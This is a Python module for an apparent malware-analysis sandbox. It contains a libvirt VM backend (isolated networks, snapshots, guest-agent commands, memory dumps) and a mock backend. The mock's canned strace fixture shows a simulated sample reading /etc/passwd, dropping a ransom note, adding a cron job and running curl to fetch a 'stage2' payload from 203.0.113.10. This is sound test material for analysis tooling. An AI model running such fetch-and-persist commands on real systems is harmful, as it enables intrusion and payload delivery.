import asyncio
import base64
import json
import os
import shutil
import stat
import subprocess
import tempfile
import time

from yemu.core import screenshots
from yemu.core.qga import AgentError, GuestAgent
from yemu.core.vm_backend import GuestCommandError, MemoryDumpError, VMBackend, shell_args

try:
    import libvirt
    import libvirt_qemu

    # libvirt prints every error to stderr as well; YEMU reports the ones that matter itself
    libvirt.registerErrorHandler(lambda ctx, err: None, None)
except ImportError:
    libvirt = libvirt_qemu = None


class _Agent:
    """The guest agent through libvirt's own channel, with the QEMU backend's file transfer (GuestAgent)."""

    def __init__(self, dom, timeout):
        self.dom = dom
        self.timeout = timeout

    async def execute(self, command, arguments=None):
        payload = json.dumps({"execute": command, **({"arguments": arguments} if arguments is not None else {})})
        try:
            reply = await asyncio.to_thread(libvirt_qemu.qemuAgentCommand, self.dom, payload, self.timeout, 0)
        except libvirt.libvirtError as e:
            raise AgentError(f"{command}: {e.get_error_message()}") from e
        return json.loads(reply)["return"]

    read_file = GuestAgent.read_file
    write_file = GuestAgent.write_file


def vnc_index(text):
    """Which of a domain's <graphics> is its VNC display, for openGraphicsFD; None without one."""
    import xml.etree.ElementTree as ET

    kinds = [g.get("type") for g in ET.fromstring(text).findall("./devices/graphics")]
    return kinds.index("vnc") if "vnc" in kinds else None


class VMManager(VMBackend):
    """libvirt / QEMU-KVM backend (Linux hosts)."""

    name = "libvirt"
    snapshot_restores_network = True

    def __init__(self, ui_callback=None):
        super().__init__(ui_callback=ui_callback)
        self._conn = None
        # Fix for libguestfs kernel access errors
        os.environ["LIBGUESTFS_BACKEND"] = "direct"

    def _get_conn(self):
        if not libvirt:
            raise RuntimeError("libvirt module not found. Please install libvirt-python.")

        if self._conn is not None:
            try:
                if self._conn.isAlive():
                    return self._conn
            except libvirt.libvirtError:
                pass
            self._conn = None

        uris = ['qemu:///system', 'qemu:///session']
        for uri in uris:
            try:
                self.logger.info(f"Attempting to connect to libvirt at {uri}...")
                self._conn = libvirt.open(uri)
                if self._conn is not None:
                    self.logger.info(f"Successfully connected to libvirt using {uri}")
                    return self._conn
            except libvirt.libvirtError as e:
                self.logger.warning(f"Failed to connect to {uri}: {e}")

        raise RuntimeError("Failed to open connection to libvirt (tried system and session)")

    def _get_domain(self, vm_name, quiet=False):
        try:
            conn = self._get_conn()
            return conn.lookupByName(vm_name)
        except libvirt.libvirtError as e:
            if quiet and e.get_error_code() == libvirt.VIR_ERR_NO_DOMAIN:
                return None
            if e.get_error_code() == libvirt.VIR_ERR_NO_DOMAIN:
                msg = f"VM '{vm_name}' not found in libvirt. Create it on the VMs page or with `yemu vm create`."
            else:
                msg = f"Libvirt error while looking up domain '{vm_name}': {e}"
            self._notify_ui(msg, "CRITICAL")
            return None

    def list_vms(self):
        try:
            conn = self._get_conn()
            domains = conn.listAllDomains(0)
            return [dom.name() for dom in domains]
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to list VMs: {e}")
            return []

    def list_snapshots(self, vm_name):
        dom = self._get_domain(vm_name)
        if not dom:
            return []
        try:
            snapshots = dom.listAllSnapshots(0)
            return [snap.getName() for snap in snapshots]
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to list snapshots for {vm_name}: {e}")
            return []

    def _remove_existing_domain(self, vm_name):
        dom = self._get_domain(vm_name, quiet=True)  # a new VM has none: not an error
        if dom is None:
            return
        self.logger.info(f"Removing existing domain: {vm_name}")
        try:
            if dom.isActive():
                dom.destroy()
        except libvirt.libvirtError:
            pass
        try:
            dom.undefine()
        except libvirt.libvirtError as e:
            self.logger.warning(f"Could not undefine domain: {e}")

    def _start_network(self, net):
        try:
            net.create()
            return True
        except libvirt.libvirtError as e:
            msg = f"Could not start network {net.name()}: {e.get_error_message()}"
            bridge = e.get_error_message().rpartition("by interface ")[2]
            if "already in use by interface" in e.get_error_message():
                # libvirt's record of its bridge is gone but the bridge is not: WSL2 distros share one kernel, so a
                # distro restart wipes /run/libvirt and leaves the bridges behind
                msg += f". It is a leftover from an earlier session; remove it with `sudo ip link delete {bridge}`."
            self._notify_ui(msg, "CRITICAL")
            return False

    async def ensure_network(self, network_name="malware-analysis", nat=False):
        try:
            conn = self._get_conn()
            net = conn.networkLookupByName(network_name)
            if not net.isActive():
                self.logger.info(f"Network {network_name} is inactive. Starting...")
                return self._start_network(net)
            return True
        except libvirt.libvirtError as e:
            if e.get_error_code() != libvirt.VIR_ERR_NO_NETWORK:
                self.logger.error(f"Error looking up network {network_name}: {e}")
                return False
            self.logger.info(f"Network {network_name} not found. Creating...")
            # NAT networks are only for provisioning; analysis networks stay isolated
            subnet, bridge = ("192.168.101", "virbr-yemuprov") if nat else ("192.168.100", "virbr-malware")
            forward = "<forward mode='nat'/>" if nat else ""
            xml = f"""
            <network>
              <name>{network_name}</name>
              {forward}
              <bridge name='{bridge}' stp='on' delay='0'/>
              <ip address='{subnet}.1' netmask='255.255.255.0'>
                <dhcp>
                  <range start='{subnet}.10' end='{subnet}.100'/>
                </dhcp>
              </ip>
            </network>
            """
            try:
                net = conn.networkDefineXML(xml)
                net.setAutostart(True)
                net.create()
                return True
            except libvirt.libvirtError as e:
                self.logger.error(f"Failed to create network: {e}")
                return False

    async def create_disk(self, disk_path, size_gb, backing_file=None):
        os.makedirs(os.path.dirname(disk_path), exist_ok=True)
        cmd = ["qemu-img", "create", "-f", "qcow2"]
        if backing_file:
            cmd += ["-b", backing_file, "-F", "qcow2", disk_path, f"{size_gb}G"]
        else:
            cmd += [disk_path, f"{size_gb}G"]

        try:
            process = await asyncio.create_subprocess_exec(
                *cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            try:
                stdout, stderr = await asyncio.wait_for(process.communicate(), timeout=60)
            except (asyncio.TimeoutError, TimeoutError):
                process.kill()
                self.logger.error("qemu-img create timed out")
                return False

            if process.returncode != 0:
                self.logger.error(f"qemu-img failed: {stderr.decode()}")
                stderr_str = stderr.decode()
                if "Permission denied" in stderr_str or "Could not open" in stderr_str:
                    if disk_path.startswith("/var/tmp/"):
                        return False
                    # its own folder: another user could have put a link at a name they can guess
                    folder = tempfile.mkdtemp(prefix="yemu-", dir="/var/tmp")
                    # libvirt's own user has to reach the disk: others may pass through, not list or write
                    os.chmod(folder, os.stat(folder).st_mode | stat.S_IXGRP | stat.S_IXOTH)
                    new_path = os.path.join(folder, os.path.basename(disk_path))
                    self.logger.warning(f"Retrying in /var/tmp as {new_path}...")
                    return await self.create_disk(new_path, size_gb, backing_file)
                return False
            os.chmod(disk_path, 0o644)
            return disk_path
        except Exception as e:
            self.logger.error(f"Disk creation failed: {e}")
            return False

    async def define_vm(self, spec):
        from yemu.core.vm_provisioner import VMProvisioner

        xml = VMProvisioner.render_libvirt_xml(spec)
        conn = self._get_conn()
        self._remove_existing_domain(spec.name)
        try:
            conn.defineXML(xml)
            return True
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to define VM: {e}")
            return False

    async def switch_network(self, vm_name, from_network, to_network):
        import xml.etree.ElementTree as ET

        dom = self._get_domain(vm_name)
        if not dom:
            return False
        try:
            await self._shutdown_gracefully(dom)
            root = ET.fromstring(dom.XMLDesc(libvirt.VIR_DOMAIN_XML_INACTIVE))
            changed = False
            for src in root.findall("./devices/interface[@type='network']/source"):
                if src.get("network") == from_network:
                    src.set("network", to_network)
                    changed = True
            if changed:
                self._get_conn().defineXML(ET.tostring(root, encoding="unicode"))
            return True
        except (libvirt.libvirtError, ET.ParseError) as e:
            self.logger.error(f"Failed to move {vm_name} to network {to_network}: {e}")
            return False

    async def _shutdown_gracefully(self, dom, timeout=120):
        """ACPI shutdown so freshly written guest data reaches disk; force off after timeout."""
        if not dom.isActive():
            return
        try:
            dom.shutdown()
        except libvirt.libvirtError:
            pass
        for _ in range(timeout // 2):
            if not dom.isActive():
                return
            await asyncio.sleep(2)
        self.logger.warning(f"{dom.name()} did not shut down in {timeout}s, forcing off")
        dom.destroy()

    async def create_snapshot(self, vm_name, snapshot_name="clean-baseline", description="Clean state"):
        dom = self._get_domain(vm_name)
        if not dom:
            return False
        if not dom.isActive():
            self.logger.warning(f"{vm_name} is off: its snapshot holds the disk only, so every run boots it")
        xml = f"""
        <domainsnapshot>
          <name>{snapshot_name}</name>
          <description>{description}</description>
        </domainsnapshot>
        """
        try:
            if snapshot_name in dom.snapshotListNames(0):  # replaced, as on the QEMU backend (yemu vm furnish)
                dom.snapshotLookupByName(snapshot_name, 0).delete(0)
            dom.snapshotCreateXML(xml, 0)
            return True
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to create snapshot: {e}")
            return False

    async def start_vm(self, vm_name, display=False, capture=None, cable=None):
        if cable:
            raise RuntimeError("libvirt VMs can't be connected to the internet gateway")
        self.logger.info(f"Starting VM: {vm_name}")
        dom = self._get_domain(vm_name)
        if not dom:
            return False
        import xml.etree.ElementTree as ET

        try:
            if dom.isActive():
                return True
            # its networks don't come back on their own after a libvirtd restart
            root = ET.fromstring(dom.XMLDesc(libvirt.VIR_DOMAIN_XML_INACTIVE))
            for src in root.findall("./devices/interface[@type='network']/source"):
                if src.get("network") and not await self.ensure_network(src.get("network")):
                    return False
            dom.create()
            return True
        except (libvirt.libvirtError, ET.ParseError) as e:
            self._notify_ui(f"Failed to start {vm_name}: {e}", "CRITICAL")
            return False

    def _agent(self, vm_name, timeout=30):
        dom = self._get_domain(vm_name)
        if dom is None:
            raise GuestCommandError(f"VM {vm_name} not found")
        return _Agent(dom, timeout)

    async def wait_for_guest_agent(self, vm_name, timeout=300):
        self.logger.info(f"Waiting for guest agent on {vm_name} (timeout {timeout}s)...")
        loop = asyncio.get_running_loop()
        deadline = loop.time() + timeout
        while True:
            try:
                await self._agent(vm_name, timeout=10).execute("guest-ping")
                self.logger.info(f"Guest agent ready for {vm_name}")
                return True
            except GuestCommandError:
                return False  # no such VM
            except AgentError as e:
                if "not configured" in str(e).lower():
                    self.logger.warning(f"{vm_name} has no guest agent channel: {e}")
                    return False
            if loop.time() >= deadline:
                self.logger.warning(f"Guest agent timeout for VM {vm_name}.")
                return False
            await asyncio.sleep(1)

    async def stop_vm(self, vm_name):
        self.logger.info(f"Stopping VM: {vm_name}")
        dom = self._get_domain(vm_name)
        if not dom:
            return False
        try:
            if dom.isActive():
                dom.destroy()
            return True
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to stop VM: {e}")
            return False

    async def inject_file(self, vm_name, local_path, guest_path):
        self.logger.info(f"Injecting {local_path} to {vm_name}:{guest_path}")
        target_name = os.path.basename(guest_path)
        remote_dir = os.path.dirname(guest_path)
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_local_file = os.path.join(tmpdir, target_name)
            shutil.copy2(local_path, tmp_local_file)
            cmd = ["virt-copy-in", "-d", vm_name, tmp_local_file, remote_dir]
            try:
                process = await asyncio.create_subprocess_exec(
                    *cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
                )
                try:
                    stdout, stderr = await asyncio.wait_for(process.communicate(), timeout=120)
                except (asyncio.TimeoutError, TimeoutError):
                    process.kill()
                    self.logger.error("virt-copy-in timed out")
                    return False

                if process.returncode != 0:
                    self.logger.error(f"virt-copy-in failed: {stderr.decode()}")
                    return False
                return True
            except Exception as e:
                self.logger.error(f"Injection failed: {e}")
                return False

    async def set_user_password(self, vm_name, user, password):
        args = {"username": user, "password": base64.b64encode(password.encode()).decode(), "crypted": False}
        try:
            await self._agent(vm_name).execute("guest-set-user-password", args)
        except (AgentError, KeyError) as e:
            raise GuestCommandError(f"guest agent: {e}") from e

    async def run_command(self, vm_name, command, shell="/bin/sh", timeout=60):
        self.logger.info(f"Running command in {vm_name}: {command}")
        agent = self._agent(vm_name)
        args = {"path": shell, "arg": shell_args(shell, command), "capture-output": True}
        try:
            pid = (await agent.execute("guest-exec", args))["pid"]
            loop = asyncio.get_running_loop()
            deadline, delay = loop.time() + timeout, 0.05
            while loop.time() < deadline:
                await asyncio.sleep(delay)  # soon at first (most commands take well under a second), then every 1 s
                delay = min(delay * 2, 1.0)
                status = await agent.execute("guest-exec-status", {"pid": pid})
                if status.get("exited"):
                    return base64.b64decode(status.get("out-data", "")).decode(errors="replace")
        except (AgentError, KeyError) as e:
            raise GuestCommandError(f"guest agent: {e}") from e
        raise GuestCommandError(f"timed out after {timeout}s in the guest: {command[:80]}")

    async def delete_vm(self, vm_name):
        """Remove the VM, its snapshots and the disks YEMU made for it; False (nothing removed) if there is none."""
        import xml.etree.ElementTree as ET

        from yemu import paths

        dom = self._get_domain(vm_name, quiet=True)
        if dom is None:
            return False
        root = ET.fromstring(dom.XMLDesc(libvirt.VIR_DOMAIN_XML_INACTIVE))
        storage = os.path.realpath(paths.vm_storage_dir())
        # only YEMU's own files (overlay disk, cloud-init seed): never a disk someone attached, nor the base images
        ours = [
            f for f in (src.get("file") for src in root.findall("./devices/disk/source"))
            if f and os.path.dirname(os.path.realpath(f)) == storage
        ]  # fmt: skip
        if dom.isActive():
            dom.destroy()
        dom.undefineFlags(
            libvirt.VIR_DOMAIN_UNDEFINE_SNAPSHOTS_METADATA
            | libvirt.VIR_DOMAIN_UNDEFINE_MANAGED_SAVE
            | libvirt.VIR_DOMAIN_UNDEFINE_NVRAM
        )
        for f in ours:
            try:
                os.remove(f)
            except FileNotFoundError:
                pass
        return True

    def guest_os(self, vm_name):
        dom = self._get_domain(vm_name)
        try:
            return "windows" if dom and "<description>yemu-os:windows</description>" in dom.XMLDesc() else "linux"
        except libvirt.libvirtError:
            return "linux"

    async def vm_state(self, vm_name):
        dom = self._get_domain(vm_name)
        if not dom:
            return "unknown"
        try:
            return "running" if dom.isActive() else "stopped"
        except libvirt.libvirtError:
            return "unknown"

    async def verify_environment(self, vm_name):
        try:
            conn = self._get_conn()
            if not conn.isAlive():
                return False, "Libvirt connection is not alive"
            dom = self._get_domain(vm_name)
            if not dom:
                return False, f"VM {vm_name} not found"
            return True, "OK"
        except Exception as e:
            return False, str(e)

    async def find_internet_facing_networks(self, vm_name):
        """Return names of libvirt networks attached to vm_name that forward traffic off-host."""
        import xml.etree.ElementTree as ET

        dom = self._get_domain(vm_name)
        if not dom:
            return ["a VM that could not be inspected"]
        exposed = []
        try:
            conn = self._get_conn()
            root = ET.fromstring(dom.XMLDesc(0))
            for src in root.findall("./devices/interface[@type='network']/source"):
                net_name = src.get("network")
                if not net_name:
                    continue
                net_root = ET.fromstring(conn.networkLookupByName(net_name).XMLDesc(0))
                if net_root.find("forward") is not None:
                    exposed.append(net_name)
            # bridge/direct interfaces put the guest straight on a host network, and user is NAT; the rest may too
            for iface in root.findall("./devices/interface"):
                if iface.get("type") not in ("network", "internal", "null"):
                    exposed.append(f"{iface.get('type')} interface")
        except (libvirt.libvirtError, ET.ParseError) as e:
            self.logger.warning(f"Could not inspect networks for {vm_name}: {e}")
            exposed.append("a network that could not be inspected")  # unknown is not isolated
        return exposed

    async def revert_to_snapshot(self, vm_name, snapshot_name="clean-baseline"):
        dom = self._get_domain(vm_name)
        if not dom:
            raise RuntimeError(f"VM {vm_name} not found")
        try:
            snap = dom.snapshotLookupByName(snapshot_name)
            dom.revertToSnapshot(snap)
            # a snapshot of the running VM (provisioning takes it so) comes back running: no boot to wait for
            self._resumed = {*getattr(self, "_resumed", set()) - {vm_name}, *([vm_name] if dom.isActive() else [])}
            return True
        except libvirt.libvirtError as e:
            self.logger.error(f"Failed to revert to snapshot {snapshot_name}: {e}")
            raise RuntimeError(f"Failed to revert to snapshot: {e}") from e

    def resumed(self, vm_name):
        return vm_name in getattr(self, "_resumed", set())

    async def sync_clock(self, vm_name):
        try:
            await self._agent(vm_name, timeout=10).execute("guest-set-time", {"time": time.time_ns()})
            return True
        except (AgentError, GuestCommandError) as e:
            self.logger.info(f"Could not set {vm_name}'s clock: {e}")
            return False

    async def screenshot(self, vm_name, path):
        dom = self._get_domain(vm_name, quiet=True)
        if dom is None:
            return False
        try:
            await asyncio.to_thread(_libvirt_screenshot, dom, self._get_conn(), path)
        except (libvirt.libvirtError, ValueError, OSError, RuntimeError) as e:
            self.logger.info(f"Screenshot of {vm_name} failed: {e}")
            return False
        return screenshots.is_png(path)

    async def dump_memory(self, vm_name, path):
        dom = self._get_domain(vm_name, quiet=True)
        if dom is None:
            return False
        try:
            free = shutil.disk_usage(os.path.dirname(path)).free
            if free < (dom.maxMemory() << 10) + (1 << 30):
                raise MemoryDumpError(
                    f"{free >> 20} MB free on the host; the guest's {dom.maxMemory() >> 10} MB need more"
                )
            # memory only: an ELF core like QEMU's dump-guest-memory (VIR_DUMP_MEMORY_ONLY, raw format)
            await asyncio.to_thread(dom.coreDumpWithFormat, path, 0, 16)
        except libvirt.libvirtError as e:
            raise MemoryDumpError(f"libvirt: {e}") from e
        if not os.access(path, os.R_OK):  # libvirtd wrote it as root or the qemu user
            raise MemoryDumpError(f"libvirt wrote the dump, but this user can't read it: {path}")
        return True

    async def vnc_endpoint(self, vm_name):
        """A connection to the domain's VNC display, opened by libvirt itself, so the display needs no port and no
        password (a domain with SPICE only falls back to virt-viewer)."""

        def open_fd():
            dom = self._get_domain(vm_name, quiet=True)
            if dom is None or not dom.isActive():
                return None
            index = vnc_index(dom.XMLDesc())
            if index is None:
                return None
            return {"fd": dom.openGraphicsFD(index, libvirt.VIR_DOMAIN_OPEN_GRAPHICS_SKIPAUTH)}

        try:
            return await asyncio.to_thread(open_fd)
        except libvirt.libvirtError as e:
            self.logger.warning("Opening the VM's screen failed: %s", e)
            return None

    async def open_gui(self, vm_name):
        self.logger.info(f"Opening GUI for {vm_name}")
        try:
            # Try to determine URI from current connection or default
            uri = "qemu:///system"
            if self._conn:
                try:
                    uri = self._conn.getURI()
                except libvirt.libvirtError:
                    pass
            subprocess.Popen(["virt-viewer", "-c", uri, "--attach", vm_name])
            return True
        except Exception as e:
            msg = f"Failed to open GUI: {e}"
            self.logger.error(msg)
            self._notify_ui(msg, "CRITICAL")
            return False

    async def inject_file_via_agent(self, vm_name, local_path, guest_path):
        self.logger.info(f"Injecting {local_path} to {vm_name}:{guest_path} via guest agent")
        try:
            await self._agent(vm_name).write_file(guest_path, local_path)
            return True
        except (OSError, AgentError, GuestCommandError) as e:
            self.logger.error(f"inject_file_via_agent failed: {e}")
            return False

    async def pull_file(self, vm_name, guest_path, local_path, max_bytes=None):
        # through the agent: the VM is still running, and a disk read (virt-copy-out) could miss the guest's
        # unflushed writes, or not start at all where libguestfs has no appliance
        self.logger.info(f"Pulling {vm_name}:{guest_path} to {local_path}")
        try:
            await self._agent(vm_name).read_file(guest_path, local_path, chunk_size=1 << 20, max_bytes=max_bytes)
            return True
        except (OSError, AgentError, GuestCommandError) as e:
            self.logger.error(f"Pull failed: {e}")
            if os.path.exists(local_path):
                os.remove(local_path)
            return False


def _libvirt_screenshot(dom, conn, path, limit=64 << 20):
    stream = conn.newStream(0)
    try:
        dom.screenshot(stream, 0, 0)
        data = bytearray()
        while chunk := stream.recv(1 << 20):
            if isinstance(chunk, int):  # -2: would block; the stream is blocking, so this is the end
                break
            data += chunk
            if len(data) > limit:
                raise ValueError("screenshot too large")
        stream.finish()
    except BaseException:
        try:
            stream.abort()
        except Exception:  # noqa: BLE001  (already failed; the original error matters)
            pass
        raise
    with open(path, "wb") as f:
        f.write(screenshots.ppm_to_png(bytes(data)) if data[:2] == b"P6" else bytes(data))


class MockGateway:
    """Stands in for gateway_vm.GatewayVM: no VM, and nothing to connect to."""

    def __init__(self):
        self.token, self.port, self.cable, self.up = "0" * 64, 9, "mock-cable", False

    async def start(self):
        self.up = True

    async def stop(self):
        self.up = False

    def running(self):
        return self.up


class MockVMManager(VMBackend):
    """Canned responses so the UI, CLI and tests run without virtualization."""

    name = "mock"
    supports_internet = True

    def new_gateway(self):
        self.gateway = MockGateway()
        return self.gateway

    def list_vms(self):
        return ["mock-ubuntu", "mock-windows"]

    async def move_pointer(self, vm_name, x, y):
        self.pointer = (x, y)
        return True

    async def click_pointer(self, vm_name, double=False):
        self.clicks = getattr(self, "clicks", []) + [(getattr(self, "pointer", None), double)]
        return True

    async def dump_memory(self, vm_name, path):
        # an ELF header and nothing else: enough for the pipeline, which tests run with Volatility stubbed out
        with open(path, "wb") as f:
            f.write(b"\x7fELF" + bytes(60))
        return True

    async def screenshot(self, vm_name, path):
        # a small frame whose colour changes with each shot, so the filmstrip has something to show
        self.shots = getattr(self, "shots", 0) + 1
        shade = (40 * self.shots) % 256
        with open(path, "wb") as f:
            f.write(screenshots.png(64, 40, bytes((shade, 80, 160)) * (64 * 40)))
        return True

    supports_clones = True

    async def prepare_clone(self, vm_name, slot, snapshot_name="clean-baseline"):
        return f"{vm_name}.clone{slot}"

    async def discard_clone(self, clone_name):
        return None

    def list_snapshots(self, vm_name):
        return ["clean-baseline", "infected-state"]

    async def ensure_network(self, network_name="malware-analysis", nat=False):
        return True

    async def switch_network(self, vm_name, from_network, to_network):
        return True

    async def create_disk(self, disk_path, size_gb, backing_file=None):
        return disk_path

    async def define_vm(self, spec):
        return True

    async def create_snapshot(self, vm_name, snapshot_name="clean-baseline", description="Clean state"):
        return True

    async def start_vm(self, vm_name, display=False, capture=None, cable=None):
        self.cable = cable
        return True

    async def wait_for_guest_agent(self, vm_name, timeout=300):
        return True

    async def stop_vm(self, vm_name):
        return True

    async def inject_file(self, vm_name, local_path, guest_path):
        import hashlib

        with open(local_path, "rb") as f:
            self.injected = {**getattr(self, "injected", {}), guest_path: hashlib.sha256(f.read()).hexdigest()}
        return True

    MOCK_STRACE = {
        "strace.1234": [
            '10:00:00.000100 execve("/malware_sample", ["/malware_sample"], 0x7ffd0 /* 9 vars */) = 0',
            '10:00:00.000400 openat(AT_FDCWD, "/etc/passwd", O_RDONLY|O_CLOEXEC) = 3',
            '10:00:00.000900 openat(AT_FDCWD, "/tmp/DECRYPT_FILES.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666) = 4',
            '10:00:00.001100 openat(AT_FDCWD, "/etc/cron.d/updater", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 5',
            '10:00:00.001200 vfork() = 1240',
            '10:00:00.003000 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.10")}, 16) = -1 ENETUNREACH',  # noqa: E501 (verbatim strace)
        ],
        "strace.1240": [
            '10:00:00.001300 execve("/usr/bin/curl", ["curl", "-s", "http://203.0.113.10/stage2"], 0x7ffd1 /* 9 vars */) = 0',  # noqa: E501 (verbatim strace)
            '10:00:00.001800 connect(3, {sa_family=AF_INET, sin_port=htons(80), sin_addr=inet_addr("203.0.113.10")}, 16) = -1 ENETUNREACH',  # noqa: E501 (verbatim strace)
        ],
    }

    # an empty but valid pcap (global header only)
    EMPTY_PCAP = bytes.fromhex("d4c3b2a1020004000000000000000000ffff000001000000")
    MOCK_DISK_DIFF = (
        "created\t64\t/home/analyst/.config/autostart/updater.desktop\n"
        "modified\t3771\t/home/analyst/.bashrc\n"
        "deleted\t220\t/home/analyst/.bash_logout\n"
        "total\t3\t\n"
    )

    async def set_user_password(self, vm_name, user, password):
        self.passwords = {**getattr(self, "passwords", {}), user: password}

    async def run_command(self, vm_name, command, shell="/bin/sh", timeout=60):
        import shlex

        if command.startswith("sha256sum "):
            path = shlex.split(command)[1]
            return f"{getattr(self, 'injected', {}).get(path, '')}  {path}"
        if command.startswith("ls -1 "):
            return "\n".join(["rules.yarc", "sample", *self.MOCK_STRACE])
        if command.startswith("find / "):
            return "/tmp/DECRYPT_FILES.txt\n/etc/cron.d/updater"
        if command.startswith("[ -f ") and command.endswith("echo done"):
            return "done"
        if command.startswith("cat ") and "/install.rc" in command:
            return "0"
        if command.startswith("cat ") and "/strace." in command:
            name = shlex.split(command)[1].rsplit("/", 1)[-1]
            return "\n".join(self.MOCK_STRACE.get(name, []))
        if command.startswith("stat -c %s"):
            return str(len(self.EMPTY_PCAP))
        if command == "command -v yara":
            return "/usr/bin/yara"
        if command.startswith("for p in "):
            return "\n".join(command[len("for p in ") :].split(";")[0].split())  # every traced PID is alive
        if command.startswith("pgrep "):
            return ""  # the mock sample has already exited
        if "strace" in command:
            return "execve('/bin/ls', ['ls'], 0x7ffd989c8d30) = 0\nopenat(AT_FDCWD, '.', O_RDONLY|O_NONBLOCK|O_CLOEXEC|O_DIRECTORY) = 3"  # noqa: E501 (verbatim strace)
        if "yara -C" in command:
            pid = command.split(" 2>")[0].split()[-1]
            if pid == "1234":
                return (
                    'suspicious_process [description="Matched a suspicious pattern in memory",author="YEMU"] 1234\n'
                    '0x10000:$s1: 58 50 45 4e 44 41 54 41\n0x10500:$s2: malicious_function_name'
                )
            return ""
        if "yara" in command and "/proc" in command:
            return """
suspicious_process [malware,stealer] /proc/1234/mem
description: "Matched a suspicious pattern in memory"
author: "YEMU"
0x10000:$s1: 58 50 45 4e 44 41 54 41
0x10500:$s2: malicious_function_name

packer_match [packer] /proc/5678/mem
0x20000:$p1: UPX!
"""
        if "cat /proc/1234/comm" in command:
            return "suspicious.elf"
        if "readlink -f /proc/1234/exe" in command:
            return "/tmp/suspicious.elf"
        if "cat /proc/1234/cmdline" in command:
            return "/tmp/suspicious.elf --payload"

        if "cat /proc/5678/comm" in command:
            return "loader"
        if "readlink -f /proc/5678/exe" in command:
            return "/usr/bin/loader"
        if "cat /proc/5678/cmdline" in command:
            return "/usr/bin/loader -d"

        return "mock output"

    async def verify_environment(self, vm_name):
        return True, "OK"

    async def vm_state(self, vm_name):
        return "stopped"

    async def find_internet_facing_networks(self, vm_name):
        return []

    async def revert_to_snapshot(self, vm_name, snapshot_name="clean-baseline"):
        return True

    async def open_gui(self, vm_name):
        self.logger.info(f"Mock: Opening GUI for {vm_name}")
        return True

    async def pull_file(self, vm_name, guest_path, local_path, max_bytes=None):
        if guest_path.endswith(".pcap"):
            with open(local_path, "wb") as f:
                f.write(self.EMPTY_PCAP)
        elif guest_path.endswith("/strace.tgz"):
            import io
            import tarfile

            with tarfile.open(local_path, "w:gz") as tar:
                for name, lines in self.MOCK_STRACE.items():
                    data = "\n".join(lines).encode()
                    info = tarfile.TarInfo(name)
                    info.size = len(data)
                    tar.addfile(info, io.BytesIO(data))
        elif guest_path.endswith("/files.diff"):  # the disk diff report (disk_diff.parse_report)
            with open(local_path, "w", encoding="utf-8") as f:
                f.write(self.MOCK_DISK_DIFF)
        return True


# Names used by the backend registry
LibvirtBackend = VMManager
MockBackend = MockVMManager
